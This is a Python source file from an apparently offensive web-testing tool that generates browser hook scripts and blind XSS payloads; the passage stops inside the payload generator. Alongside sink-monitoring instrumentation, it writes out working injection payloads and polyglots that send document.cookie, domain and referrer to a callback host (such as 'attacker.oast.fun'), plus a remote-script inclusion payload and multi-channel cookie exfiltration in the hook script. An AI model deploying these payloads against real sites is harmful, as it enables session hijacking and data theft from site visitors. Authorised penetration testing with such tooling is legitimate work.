"""
Hook Script Generator.
Generates JavaScript files to hook into dangerous sinks in the browser.

Includes:
- HookScriptGenerator: Basic hook for manual testing
- IASTHookGenerator: Advanced IAST hooks for automated canary detection
- BlindPayloadGenerator: Generate blind XSS/SSRF payloads with OOB callbacks
"""

import logging
import secrets
from pathlib import Path
from typing import List, Optional, Dict, Any
from dataclasses import dataclass, field
from datetime import datetime
from enum import Enum

logger = logging.getLogger(__name__)


# =============================================================================
# IAST Finding Data Structure
# =============================================================================

@dataclass
class IASTFinding:
    """Represents a verified dynamic finding from IAST hooks."""
    sink_type: str              # e.g., "eval", "fetch", "document.write"
    sink_function: str          # Full function name called
    payload: str                # The payload that triggered the sink
    canary_matched: str         # The canary token that was detected
    timestamp: datetime = field(default_factory=datetime.now)
    url: str = ""               # Page URL where finding occurred
    stack_trace: str = ""       # JavaScript stack trace
    request_url: Optional[str] = None  # For fetch/XHR: the request URL
    request_method: Optional[str] = None  # For fetch/XHR: GET/POST
    severity: str = "high"      # Risk severity
    
    def to_dict(self) -> dict:
        """Convert to dictionary for JSON serialization."""
        return {
            "sink_type": self.sink_type,
            "sink_function": self.sink_function,
            "payload": self.payload,
            "canary_matched": self.canary_matched,
            "timestamp": self.timestamp.isoformat(),
            "url": self.url,
            "stack_trace": self.stack_trace,
            "request_url": self.request_url,
            "request_method": self.request_method,
            "severity": self.severity
        }


# =============================================================================
# IAST Hook Generator - Advanced hooks for Interactive Security Testing
# =============================================================================

class IASTHookGenerator:
    """
    Generates advanced IAST JavaScript hooks for Interactive Application Security Testing.
    
    These hooks:
    - Proxy dangerous sinks (fetch, XMLHttpRequest, eval, document.write, etc.)
    - Detect canary tokens in sink arguments
    - Report matches via console.log with [IAST_MATCH] prefix
    - Optionally send beacons to collector endpoint
    - Support blind XSS detection via OOB callbacks
    """
    
    # Default canary tokens to detect
    DEFAULT_CANARIES = [
        "jsanalyzer_test_payload",
        "jsanalyzer_xss_canary",
        "jsanalyzer_sqli_canary",
        "jsanalyzer_rce_canary",
        "CANARY_TOKEN_XSS",
        "CANARY_TOKEN_INJECT"
    ]
    
    def __init__(
        self,
        output_dir: Optional[str] = None,
        canary_tokens: Optional[List[str]] = None,
        beacon_endpoint: Optional[str] = None,
        oob_callback_url: Optional[str] = None,
        verbose: bool = True
    ):
        """
        Initialize IAST Hook Generator.
        
        Args:
            output_dir: Directory to save generated hook files
            canary_tokens: List of canary strings to detect in sink arguments
            beacon_endpoint: Optional URL to send beacon requests when canary detected
            oob_callback_url: Optional URL for OOB/blind XSS callbacks (e.g., interact.sh)
            verbose: Whether to log all sink calls (not just canary matches)
        """
        self.output_dir = Path(output_dir) if output_dir else None
        self.canary_tokens = canary_tokens or self.DEFAULT_CANARIES
        self.beacon_endpoint = beacon_endpoint
        self.oob_callback_url = oob_callback_url
        self.verbose = verbose
    
    def generate_hook_script(self) -> str:
        """
        Generate the complete IAST hook JavaScript payload.
        
        Returns:
            JavaScript code as string ready for injection via page.add_init_script
        """
        canaries_json = str(self.canary_tokens).replace("'", '"')
        beacon_url = f'"{self.beacon_endpoint}"' if self.beacon_endpoint else 'null'
        oob_url = f'"{self.oob_callback_url}"' if self.oob_callback_url else 'null'
        verbose_flag = 'true' if self.verbose else 'false'
        
        hook_script = f'''
(function() {{
    "use strict";
    
    // =========================================================================
    // JSAnalyzer IAST Hooks v1.1 - With Blind/OOB Detection Support
    // Interactive Application Security Testing Runtime Instrumentation
    // =========================================================================
    
    const IAST_CONFIG = {{
        canaryTokens: {canaries_json},
        beaconEndpoint: {beacon_url},
        oobCallbackUrl: {oob_url},
        verbose: {verbose_flag},
        prefix: "[IAST_MATCH]",
        logPrefix: "[IAST_LOG]",
        blindPrefix: "[BLIND_XSS]"
    }};
    
    // Track reported findings to avoid duplicates
    const reportedFindings = new Set();
    
    // =========================================================================
    // Utility Functions
    // =========================================================================
    
    function containsCanary(value) {{
        if (value === null || value === undefined) return null;
        const str = String(value);
        for (const canary of IAST_CONFIG.canaryTokens) {{
            if (str.includes(canary)) {{
                return canary;
            }}
        }}
        return null;
    }}
    
    function getStackTrace() {{
        try {{
            throw new Error('IAST Stack Trace');
        }} catch (e) {{
            return e.stack || '';
        }}
    }}
    
    function createFindingId(sink, payload, canary) {{
        return `${{sink}}:${{canary}}:${{payload.substring(0, 100)}}`;
    }}
    
    function reportMatch(sinkType, sinkFunction, payload, canary, extraData = {{}}) {{
        const findingId = createFindingId(sinkFunction, payload, canary);
        if (reportedFindings.has(findingId)) return;
        reportedFindings.add(findingId);
        
        const finding = {{
            type: "IAST_FINDING",
            sink_type: sinkType,
            sink_function: sinkFunction,
            payload: String(payload).substring(0, 5000),
            canary_matched: canary,
            url: window.location.href,
            timestamp: new Date().toISOString(),
            stack_trace: getStackTrace(),
            ...extraData
        }};
        
        // Log with special prefix for Playwright to capture
        console.log(IAST_CONFIG.prefix, JSON.stringify(finding));
        
        // Send beacon if endpoint configured
        if (IAST_CONFIG.beaconEndpoint) {{
            try {{
                navigator.sendBeacon(
                    IAST_CONFIG.beaconEndpoint,
                    JSON.stringify(finding)
                );
            }} catch (e) {{
                // Beacon failed, but console.log should work
            }}
        }}
    }}
    
    function logSinkCall(sinkFunction, args) {{
        if (IAST_CONFIG.verbose) {{
            console.log(IAST_CONFIG.logPrefix, sinkFunction, "called with:", args);
        }}
    }}
    
    function checkAndReport(sinkType, sinkFunction, value, extraData = {{}}) {{
        const canary = containsCanary(value);
        if (canary) {{
            reportMatch(sinkType, sinkFunction, value, canary, extraData);
            return true;
        }}
        return false;
    }}
    
    // =========================================================================
    // Hook: window.eval
    // =========================================================================
    
    const originalEval = window.eval;
    window.eval = function(code) {{
        logSinkCall("eval", arguments);
        checkAndReport("code_execution", "eval", code);
        return originalEval.apply(this, arguments);
    }};
    Object.defineProperty(window, 'eval', {{ writable: false, configurable: false }});
    
    // =========================================================================
    // Hook: Function constructor (alternative to eval)
    // =========================================================================
    
    const OriginalFunction = window.Function;
    window.Function = function(...args) {{
        const code = args.join(' ');
        logSinkCall("Function", args);
        checkAndReport("code_execution", "Function", code);
        return new OriginalFunction(...args);
    }};
    window.Function.prototype = OriginalFunction.prototype;
    
    // =========================================================================
    // Hook: setTimeout/setInterval with string argument
    // =========================================================================
    
    const originalSetTimeout = window.setTimeout;
    window.setTimeout = function(callback, delay, ...args) {{
        if (typeof callback === 'string') {{
            logSinkCall("setTimeout(string)", [callback]);
            checkAndReport("code_execution", "setTimeout", callback);
        }}
        return originalSetTimeout.apply(this, arguments);
    }};
    
    const originalSetInterval = window.setInterval;
    window.setInterval = function(callback, delay, ...args) {{
        if (typeof callback === 'string') {{
            logSinkCall("setInterval(string)", [callback]);
            checkAndReport("code_execution", "setInterval", callback);
        }}
        return originalSetInterval.apply(this, arguments);
    }};
    
    // =========================================================================
    // Hook: document.write / document.writeln
    // =========================================================================
    
    const originalWrite = document.write.bind(document);
    const originalWriteln = document.writeln.bind(document);
    
    document.write = function(...args) {{
        const content = args.join('');
        logSinkCall("document.write", args);
        checkAndReport("dom_xss", "document.write", content);
        return originalWrite(...args);
    }};
    
    document.writeln = function(...args) {{
        const content = args.join('');
        logSinkCall("document.writeln", args);
        checkAndReport("dom_xss", "document.writeln", content);
        return originalWriteln(...args);
    }};
    
    // =========================================================================
    // Hook: innerHTML / outerHTML
    // =========================================================================
    
    const elementProto = window.Element.prototype;
    const originalInnerHTMLDesc = Object.getOwnPropertyDescriptor(elementProto, 'innerHTML');
    const originalOuterHTMLDesc = Object.getOwnPropertyDescriptor(elementProto, 'outerHTML');
    
    if (originalInnerHTMLDesc && originalInnerHTMLDesc.set) {{
        Object.defineProperty(elementProto, 'innerHTML', {{
            get: originalInnerHTMLDesc.get,
            set: function(value) {{
                logSinkCall("innerHTML", [value]);
                checkAndReport("dom_xss", "innerHTML", value);
                return originalInnerHTMLDesc.set.call(this, value);
            }},
            configurable: true
        }});
    }}
    
    if (originalOuterHTMLDesc && originalOuterHTMLDesc.set) {{
        Object.defineProperty(elementProto, 'outerHTML', {{
            get: originalOuterHTMLDesc.get,
            set: function(value) {{
                logSinkCall("outerHTML", [value]);
                checkAndReport("dom_xss", "outerHTML", value);
                return originalOuterHTMLDesc.set.call(this, value);
            }},
            configurable: true
        }});
    }}
    
    // =========================================================================
    // Hook: insertAdjacentHTML
    // =========================================================================
    
    const originalInsertAdjacentHTML = elementProto.insertAdjacentHTML;
    elementProto.insertAdjacentHTML = function(position, html) {{
        logSinkCall("insertAdjacentHTML", [position, html]);
        checkAndReport("dom_xss", "insertAdjacentHTML", html);
        return originalInsertAdjacentHTML.call(this, position, html);
    }};
    
    // =========================================================================
    // Hook: appendChild / insertBefore / replaceChild (DOM manipulation)
    // =========================================================================
    
    const originalAppendChild = elementProto.appendChild;
    elementProto.appendChild = function(child) {{
        // Check if appending script or element with dangerous attributes
        if (child && child.tagName) {{
            logSinkCall("appendChild", [child.tagName]);
            if (child.tagName === 'SCRIPT' && child.src) {{
                checkAndReport("dom_xss", "appendChild.script", child.src);
            }}
            if (child.innerHTML) {{
                checkAndReport("dom_xss", "appendChild.innerHTML", child.innerHTML);
            }}
        }}
        return originalAppendChild.call(this, child);
    }};
    
    const originalInsertBefore = elementProto.insertBefore;
    elementProto.insertBefore = function(newNode, referenceNode) {{
        if (newNode && newNode.tagName) {{
            logSinkCall("insertBefore", [newNode.tagName]);
            if (newNode.tagName === 'SCRIPT' && newNode.src) {{
                checkAndReport("dom_xss", "insertBefore.script", newNode.src);
            }}
            if (newNode.innerHTML) {{
                checkAndReport("dom_xss", "insertBefore.innerHTML", newNode.innerHTML);
            }}
        }}
        return originalInsertBefore.call(this, newNode, referenceNode);
    }};
    
    const originalReplaceChild = elementProto.replaceChild;
    elementProto.replaceChild = function(newChild, oldChild) {{
        if (newChild && newChild.tagName) {{
            logSinkCall("replaceChild", [newChild.tagName]);
            if (newChild.tagName === 'SCRIPT' && newChild.src) {{
                checkAndReport("dom_xss", "replaceChild.script", newChild.src);
            }}
            if (newChild.innerHTML) {{
                checkAndReport("dom_xss", "replaceChild.innerHTML", newChild.innerHTML);
            }}
        }}
        return originalReplaceChild.call(this, newChild, oldChild);
    }};
    
    // =========================================================================
    // Hook: DOMParser.parseFromString
    // =========================================================================
    
    if (window.DOMParser) {{
        const OriginalDOMParser = window.DOMParser;
        window.DOMParser = function() {{
            const parser = new OriginalDOMParser();
            const originalParseFromString = parser.parseFromString.bind(parser);
            
            parser.parseFromString = function(str, type) {{
                logSinkCall("DOMParser.parseFromString", [str.substring(0, 100), type]);
                if (type === 'text/html' || type === 'application/xhtml+xml') {{
                    checkAndReport("dom_xss", "DOMParser.parseFromString", str);
                }}
                return originalParseFromString(str, type);
            }};
            
            return parser;
        }};
        window.DOMParser.prototype = OriginalDOMParser.prototype;
    }}
    
    // =========================================================================
    // Hook: window.fetch
    // =========================================================================
    
    const originalFetch = window.fetch;
    window.fetch = function(input, init) {{
        const url = typeof input === 'string' ? input : input.url;
        const method = init?.method || 'GET';
        const body = init?.body;
        
        logSinkCall("fetch", [url, init]);
        
        // Check URL for canary
        checkAndReport("ssrf", "fetch", url, {{
            request_url: url,
            request_method: method
        }});
        
        // Normalize body to string for canary detection
        if (body) {{
            let bodyStr = '';
            try {{
                if (typeof body === 'string') {{
                    bodyStr = body;
                }} else if (body instanceof FormData) {{
                    // Extract FormData entries
                    const entries = [];
                    for (const [key, value] of body.entries()) {{
                        entries.push(`${{key}}=${{value}}`);
                    }}
                    bodyStr = entries.join('&');
                }} else if (body instanceof Blob) {{
                    // Can't synchronously read Blob, but log type
                    bodyStr = `[Blob: ${{body.type}}, size: ${{body.size}}]`;
                    // Note: For full check, would need async text() but that breaks flow
                }} else if (body instanceof ArrayBuffer) {{
                    // Convert to string (may be binary)
                    bodyStr = `[ArrayBuffer: size ${{body.byteLength}}]`;
                }} else if (body instanceof URLSearchParams) {{
                    bodyStr = body.toString();
                }} else if (typeof body === 'object') {{
                    // JSON or plain object
                    bodyStr = JSON.stringify(body);
                }} else {{
                    bodyStr = String(body);
                }}
            }} catch (e) {{
                bodyStr = '[body serialization failed]';
            }}
            
            checkAndReport("data_exfil", "fetch.body", bodyStr, {{
                request_url: url,
                request_method: method,
                body_type: body.constructor.name
            }});
        }}
        
        return originalFetch.apply(this, arguments);
    }};
    
    // =========================================================================
    // Hook: XMLHttpRequest
    // =========================================================================
    
    const OriginalXHR = window.XMLHttpRequest;
    window.XMLHttpRequest = function() {{
        const xhr = new OriginalXHR();
        let requestUrl = '';
        let requestMethod = 'GET';
        
        const originalOpen = xhr.open.bind(xhr);
        xhr.open = function(method, url, ...args) {{
            requestMethod = method;
            requestUrl = url;
            logSinkCall("XMLHttpRequest.open", [method, url]);
            checkAndReport("ssrf", "XMLHttpRequest.open", url, {{
                request_url: url,
                request_method: method
            }});
            return originalOpen(method, url, ...args);
        }};
        
        const originalSend = xhr.send.bind(xhr);
        xhr.send = function(body) {{
            if (body) {{
                // Normalize body like fetch
                let bodyStr = '';
                try {{
                    if (typeof body === 'string') {{
                        bodyStr = body;
                    }} else if (body instanceof FormData) {{
                        const entries = [];
                        for (const [key, value] of body.entries()) {{
                            entries.push(`${{key}}=${{value}}`);
                        }}
                        bodyStr = entries.join('&');
                    }} else if (body instanceof Blob) {{
                        bodyStr = `[Blob: ${{body.type}}, size: ${{body.size}}]`;
                    }} else if (body instanceof ArrayBuffer) {{
                        bodyStr = `[ArrayBuffer: size ${{body.byteLength}}]`;
                    }} else {{
                        bodyStr = String(body);
                    }}
                }} catch (e) {{
                    bodyStr = '[body serialization failed]';
                }}
                
                logSinkCall("XMLHttpRequest.send", [bodyStr]);
                checkAndReport("data_exfil", "XMLHttpRequest.send", bodyStr, {{
                    request_url: requestUrl,
                    request_method: requestMethod
                }});
            }}
            return originalSend(body);
        }};
        
        // Hook onreadystatechange for response-based XSS
        const originalOnReadyStateChange = xhr.onreadystatechange;
        Object.defineProperty(xhr, 'onreadystatechange', {{
            get: function() {{
                return originalOnReadyStateChange;
            }},
            set: function(handler) {{
                const wrappedHandler = function() {{
                    // Check response when ready
                    if (xhr.readyState === 4 && xhr.status === 200) {{
                        const responseText = xhr.responseText;
                        if (responseText && responseText.length < 1000000) {{  // Avoid huge responses
                            logSinkCall("XMLHttpRequest.response", [responseText.substring(0, 200)]);
                            checkAndReport("xss_response", "XMLHttpRequest.responseText", responseText, {{
                                request_url: requestUrl,
                                status: xhr.status
                            }});
                        }}
                    }}
                    // Call original handler
                    if (handler) {{
                        return handler.apply(this, arguments);
                    }}
                }};
                originalOnReadyStateChange = wrappedHandler;
            }},
            configurable: true
        }});
        
        return xhr;
    }};
    window.XMLHttpRequest.prototype = OriginalXHR.prototype;
    
    // =========================================================================
    // Hook: location assignments (open redirect / XSS)
    // =========================================================================
    
    const locationProps = ['href', 'assign', 'replace'];
    
    // Hook window.location.assign and window.location.replace
    const originalAssign = window.location.assign.bind(window.location);
    const originalReplace = window.location.replace.bind(window.location);
    
    window.location.assign = function(url) {{
        logSinkCall("location.assign", [url]);
        checkAndReport("open_redirect", "location.assign", url);
        return originalAssign(url);
    }};
    
    window.location.replace = function(url) {{
        logSinkCall("location.replace", [url]);
        checkAndReport("open_redirect", "location.replace", url);
        return originalReplace(url);
    }};
    
    // =========================================================================
    // Hook: postMessage (for message-based attacks)
    // =========================================================================
    
    const originalPostMessage = window.postMessage.bind(window);
    window.postMessage = function(message, targetOrigin, transfer) {{
        logSinkCall("postMessage", [message, targetOrigin]);
        const msgStr = typeof message === 'string' ? message : JSON.stringify(message);
        checkAndReport("postmessage", "postMessage", msgStr, {{
            target_origin: targetOrigin
        }});
        return originalPostMessage(message, targetOrigin, transfer);
    }};
    
    // Listen for incoming postMessages with origin validation
    window.addEventListener('message', function(event) {{
        const msgStr = typeof event.data === 'string' ? event.data : JSON.stringify(event.data);
        
        // Track origin for potential issues
        const currentOrigin = window.location.origin;
        const sameOrigin = event.origin === currentOrigin;
        
        // Detect dangerous patterns in message
        const isDangerous = (
            msgStr.includes('<script') ||
            msgStr.includes('javascript:') ||
            msgStr.includes('onerror=') ||
            msgStr.includes('eval(') ||
            /exec|redirect|navigate|location/i.test(msgStr)
        );
        
        // Only report if dangerous pattern or cross-origin
        if (isDangerous || !sameOrigin) {{
            checkAndReport("postmessage_receive", "message_event", msgStr, {{
                origin: event.origin,
                same_origin: sameOrigin,
                dangerous_pattern: isDangerous,
                target_window: event.source === window.parent ? 'parent' : 'other'
            }});
        }}
        
        if (IAST_CONFIG.verbose) {{
            logSinkCall("postMessage.receive", [msgStr, event.origin, sameOrigin]);
        }}
    }}, true);
    
    // =========================================================================
    // Hook: WebSocket
    // =========================================================================
    
    const OriginalWebSocket = window.WebSocket;
    window.WebSocket = function(url, protocols) {{
        logSinkCall("WebSocket", [url, protocols]);
        checkAndReport("websocket", "WebSocket", url);
        
        const ws = new OriginalWebSocket(url, protocols);
        const originalSend = ws.send.bind(ws);
        
        ws.send = function(data) {{
            logSinkCall("WebSocket.send", [data]);
            checkAndReport("websocket_data", "WebSocket.send", data);
            return originalSend(data);
        }};
        
        return ws;
    }};
    window.WebSocket.prototype = OriginalWebSocket.prototype;
    
    // =========================================================================
    // Blind XSS / OOB Callback Support
    // =========================================================================
    
    function sendOOBCallback(eventType, data) {{
        if (!IAST_CONFIG.oobCallbackUrl) return;
        
        try {{
            const payload = {{
                type: "BLIND_XSS_CALLBACK",
                event: eventType,
                url: window.location.href,
                domain: document.domain,
                cookie: document.cookie,
                referrer: document.referrer,
                localStorage: Object.keys(localStorage || {{}}).slice(0, 10),
                timestamp: new Date().toISOString(),
                userAgent: navigator.userAgent,
                ...data
            }};
            
            // Try multiple exfiltration methods for reliability
            
            // Method 1: fetch (modern, supports POST)
            try {{
                fetch(IAST_CONFIG.oobCallbackUrl, {{
                    method: 'POST',
                    mode: 'no-cors',
                    body: JSON.stringify(payload)
                }});
            }} catch (e) {{}}
            
            // Method 2: Image beacon (works even with strict CSP)
            try {{
                const img = new Image();
                img.src = IAST_CONFIG.oobCallbackUrl + 
                    '?c=' + encodeURIComponent(document.cookie) +
                    '&d=' + encodeURIComponent(document.domain) +
                    '&t=' + Date.now();
            }} catch (e) {{}}
            
            // Method 3: sendBeacon (doesn't block)
            try {{
                navigator.sendBeacon(IAST_CONFIG.oobCallbackUrl, JSON.stringify(payload));
            }} catch (e) {{}}
            
            console.log(IAST_CONFIG.blindPrefix, "OOB callback sent:", eventType);
            
        }} catch (e) {{
            console.warn(IAST_CONFIG.blindPrefix, "OOB callback failed:", e);
        }}
    }}
    
    // Trigger blind XSS callback immediately on script execution
    if (IAST_CONFIG.oobCallbackUrl) {{
        sendOOBCallback("script_executed", {{
            executionContext: "page_load",
            injectionPoint: document.currentScript ? document.currentScript.src : "inline"
        }});
    }}
    
    // Also trigger on DOM ready
    if (IAST_CONFIG.oobCallbackUrl) {{
        if (document.readyState === 'complete') {{
            sendOOBCallback("dom_ready", {{}});
        }} else {{
            window.addEventListener('DOMContentLoaded', function() {{
                sendOOBCallback("dom_ready", {{}});
            }});
        }}
    }}
    
    // =========================================================================
    // Initialization Complete
    // =========================================================================
    
    console.log("%c[JSAnalyzer IAST] Hooks Loaded Successfully", "color: #00ff00; font-size: 12px; font-weight: bold;");
    console.log("%c[JSAnalyzer IAST] Monitoring: eval, Function, setTimeout, setInterval, document.write, innerHTML, outerHTML, insertAdjacentHTML, appendChild, insertBefore, replaceChild, DOMParser.parseFromString, fetch, XMLHttpRequest (req+resp), location, postMessage, WebSocket", "color: #00aaff; font-size: 10px;");
    console.log("%c[JSAnalyzer IAST] Canary Tokens:", "color: #ffaa00;", IAST_CONFIG.canaryTokens);
    if (IAST_CONFIG.oobCallbackUrl) {{
        console.log("%c[JSAnalyzer IAST] Blind XSS OOB Callback:", "color: #ff00ff;", IAST_CONFIG.oobCallbackUrl);
    }}
    
}})();
'''
        return hook_script
    
    def generate_blind_xss_payload(self, canary_url: str) -> str:
        """
        Generate a minimal blind XSS payload that calls back to the canary URL.
        
        This is a standalone payload (not the full IAST hooks) designed for
        injection into vulnerable parameters.
        
        Args:
            canary_url: The OOB callback URL
            
        Returns:
            JavaScript payload string
        """
        return f'''<script>
(function(){{
    var d=document,c=d.cookie,u=d.domain;
    fetch("{canary_url}?c="+encodeURIComponent(c)+"&d="+u);
    new Image().src="{canary_url}?c="+encodeURIComponent(c)+"&d="+u;
}})();
</script>'''
    
    def generate_blind_xss_polyglots(self, canary_url: str) -> List[str]:
        """
        Generate multiple blind XSS polyglot payloads for different contexts.
        
        Args:
            canary_url: The OOB callback URL
            
        Returns:
            List of polyglot payloads
        """
        return [
            # Script tag
            f'<script>fetch("{canary_url}?c="+document.cookie)</script>',
            
            # Image onerror
            f'<img src=x onerror="fetch(\'{canary_url}?c=\'+document.cookie)">',
            
            # SVG onload
            f'<svg onload="fetch(\'{canary_url}?d=\'+document.domain)">',
            
            # Body onload
            f'<body onload="new Image().src=\'{canary_url}?t=\'+Date.now()">',
            
            # Iframe src
            f'<iframe src="{canary_url}?r="+encodeURIComponent(document.referrer)></iframe>',
            
            # Event handler escape
            f'\'-fetch("{canary_url}")-\'',
            
            # JavaScript protocol
            f'javascript:fetch("{canary_url}?x=1")//',
            
            # External script
            f'"><script src="{canary_url}/hook.js"></script>',
            
            # Input autofocus
            f'<input autofocus onfocus="fetch(\'{canary_url}\')">',
            
            # Details/summary
            f'<details open ontoggle="fetch(\'{canary_url}\')"><summary>x</summary></details>',
        ]
    
    def generate_file(self, filename: str = "iast_hooks.js") -> Optional[Path]:
        """
        Generate and save IAST hook script to file.
        
        Args:
            filename: Name of the output file
            
        Returns:
            Path to generated file, or None if no output_dir configured
        """
        if not self.output_dir:
            logger.warning("No output directory configured for IASTHookGenerator")
            return None
        
        self.output_dir.mkdir(parents=True, exist_ok=True)
        file_path = self.output_dir / filename
        
        hook_script = self.generate_hook_script()
        with open(file_path, 'w', encoding='utf-8') as f:
            f.write(hook_script)
        
        logger.info(f"Generated IAST Hook Script: {file_path}")
        return file_path


# =============================================================================
# Original Hook Script Generator (preserved for backward compatibility)
# =============================================================================

class HookScriptGenerator:
    """
    Generates a hooking script for dynamic analysis.
    """
    
    def __init__(self, output_dir: str):
        self.output_dir = Path(output_dir)
        
    def generate(self, domain: str) -> str:
        """Generate hook.js file."""
        hook_code = """
(function() {
    console.log("%c[JSAnalyzer] Hooks Loaded", "color: #00ff00; font-size: 14px; font-weight: bold;");
    
    function logSink(sink, payload) {
        console.groupCollapsed(`%c[VULN] ${sink} called`, "color: red; font-weight: bold;");
        console.log("Payload:", payload);
        console.trace();
        console.groupEnd();
    }

    // Hook eval
    const originalEval = window.eval;
    window.eval = function(code) {
        logSink('eval', code);
        return originalEval.apply(this, arguments);
    };

    // Hook setTimeout/setInterval (often used for code exec)
    const originalSetTimeout = window.setTimeout;
    window.setTimeout = function(cb, delay) {
        if (typeof cb === 'string') {
            logSink('setTimeout(string)', cb);
        }
        return originalSetTimeout.apply(this, arguments);
    };
    
    const originalSetInterval = window.setInterval;
    window.setInterval = function(cb, delay) {
        if (typeof cb === 'string') {
            logSink('setInterval(string)', cb);
        }
        return originalSetInterval.apply(this, arguments);
    };

    // Hook innerHTML (via Object.defineProperty on Element.prototype)
    // This is tricky but effective
    const elementProto = window.Element.prototype;
    const originalInnerHTML = Object.getOwnPropertyDescriptor(elementProto, 'innerHTML');
    
    if (originalInnerHTML) {
        Object.defineProperty(elementProto, 'innerHTML', {
            get: function() {
                return originalInnerHTML.get.call(this);
            },
            set: function(val) {
                // heuristic: only log if it looks like HTML with script or dangerous tags
                if (val && /<script|javascript:|onerror=/i.test(val)) {
                    logSink('innerHTML', val);
                }
                return originalInnerHTML.set.call(this, val);
            }
        });
    }
    
    // Hook document.write
    const originalWrite = document.write;
    document.write = function(content) {
        logSink('document.write', content);
        return originalWrite.apply(this, arguments);
    };

    // Hook window.postMessage to listen for incoming messages (Auditor)
    window.addEventListener('message', function(event) {
        console.groupCollapsed(`%c[MSG] postMessage received from ${event.origin}`, "color: orange;");
        console.log("Data:", event.data);
        console.groupEnd();
    }, true); // Capture phase

})();
"""
        
        file_path = self.output_dir / f"hooks_{domain}.js"
        with open(file_path, 'w', encoding='utf-8') as f:
            f.write(hook_code)
            
        logger.info(f"Generated Hook Script: {file_path}")
        return str(file_path)


# =============================================================================
# Blind Payload Generator - Payloads for OOB/Blind Vulnerability Detection
# =============================================================================

class BlindPayloadType(Enum):
    """Types of blind payloads."""
    BLIND_XSS = "blind_xss"
    BLIND_SSRF = "blind_ssrf"
    BLIND_XXE = "blind_xxe"
    BLIND_RCE = "blind_rce"
    BLIND_SQLI = "blind_sqli"


@dataclass
class BlindPayload:
    """Represents a blind payload with OOB callback."""
    payload_id: str
    payload_type: BlindPayloadType
    payload: str
    canary_url: str
    description: str
    encoding: str = "none"  # none, base64, url, html
    context: str = "generic"  # html, js, url, header, json
    
    def to_dict(self) -> Dict[str, Any]:
        """Convert to dictionary for JSON serialization."""
        return {
            "payload_id": self.payload_id,
            "payload_type": self.payload_type.value,
            "payload": self.payload,
            "canary_url": self.canary_url,
            "description": self.description,
            "encoding": self.encoding,
            "context": self.context
        }


class BlindPayloadGenerator:
    """
    Generates blind payloads for Out-of-Band (OOB) vulnerability detection.
    
    Blind vulnerabilities don't produce immediate responses. Instead, they trigger
    callbacks to external servers (canary URLs) that prove exploitation occurred.
    
    Supported payload types:
    - Blind XSS: Payload executes in victim's browser and calls back
    - Blind SSRF: Server fetches attacker-controlled URL
    - Blind XXE: XML parser fetches external entity
    - Blind RCE: Command injection triggers outbound request
    - Blind SQLi: Database makes DNS/HTTP request
    
    Example:
        generator = BlindPayloadGenerator(canary_base_url="http://attacker.oast.fun")
        payloads = generator.generate_blind_xss_payloads(finding_id="XSS-001")
        for p in payloads:
            print(p.payload)
    """
    
    def __init__(
        self,
        canary_base_url: str = "http://canary.example.com",
        output_dir: Optional[str] = None
    ):
        """
        Initialize Blind Payload Generator.
        
        Args:
            canary_base_url: Base URL for OOB callbacks (e.g., interact.sh URL)
            output_dir: Directory to save generated payload files
        """
        self.canary_base_url = canary_base_url.rstrip('/')
        self.output_dir = Path(output_dir) if output_dir else None
    
    def _generate_payload_id(self) -> str:
        """Generate unique payload identifier."""
        return secrets.token_urlsafe(8)
    
    def _create_canary_url(self, payload_id: str, payload_type: str) -> str:
        """Create a unique canary URL for tracking."""
        return f"{self.canary_base_url}/{payload_type}/{payload_id}"
    
    # =========================================================================
    # Blind XSS Payloads
    # =========================================================================
    
    def generate_blind_xss_payloads(
        self,
        finding_id: Optional[str] = None,
        include_polyglots: bool = True
    ) -> List[BlindPayload]:
        """
        Generate blind XSS payloads that callback to canary URL.
        
        These payloads execute in the victim's browser and exfiltrate data
        (cookies, DOM, etc.) to the canary URL, proving XSS exploitation.
        
        Args:
            finding_id: Optional finding ID to include in callback
            include_polyglots: Include polyglot payloads that work in multiple contexts
            
        Returns:
            List of BlindPayload objects
        """
        payloads: List[BlindPayload] = []
        
        # Basic fetch-based exfiltration (HTML context)
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "xss")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_XSS,
            payload=f'<script>fetch("{canary}?c="+document.cookie)</script>',
            canary_url=canary,
            description="Basic blind XSS - exfiltrates cookies via fetch",
            context="html",
            encoding="none"
        ))
        
        # Image-based exfiltration (HTML context, bypasses some CSP)
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "xss")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_XSS,
            payload=f'<img src=x onerror="new Image().src=\'{canary}?c=\'+document.cookie">',
            canary_url=canary,
            description="Image onerror blind XSS - exfiltrates cookies",
            context="html",
            encoding="none"
        ))
        
        # SVG-based payload (HTML context)
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "xss")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_XSS,
            payload=f'<svg onload="fetch(\'{canary}?d=\'+document.domain)">',
            canary_url=canary,
            description="SVG onload blind XSS - exfiltrates domain",
            context="html",
            encoding="none"
        ))
        
        # External script inclusion (HTML context)
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "xss")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_XSS,
            payload=f'"><script src="{canary}/hook.js"></script>',
            canary_url=canary,
            description="External script inclusion - loads remote JS",
            context="html",
            encoding="none"
        ))
        
        # Iframe-based exfiltration (HTML context)
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "xss")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_XSS,
            payload=f'<iframe src="{canary}?ref="+encodeURIComponent(document.referrer)></iframe>',
            canary_url=canary,
            description="Iframe blind XSS - exfiltrates referrer",
            context="html",
            encoding="none"
        ))
        
        # Body onload (HTML context, good for email)
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "xss")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_XSS,
            payload=f'<body onload="fetch(\'{canary}?t=\'+Date.now())">',
            canary_url=canary,
            description="Body onload blind XSS - confirms execution",
            context="html",
            encoding="none"
        ))
        
        # Script context payload (no tags, direct JS)
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "xss")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_XSS,
            payload=f'fetch("{canary}?cookie="+document.cookie)',
            canary_url=canary,
            description="Script context - direct eval/setTimeout injection",
            context="script",
            encoding="none"
        ))
        
        # Attribute context payload (event handler breakout)
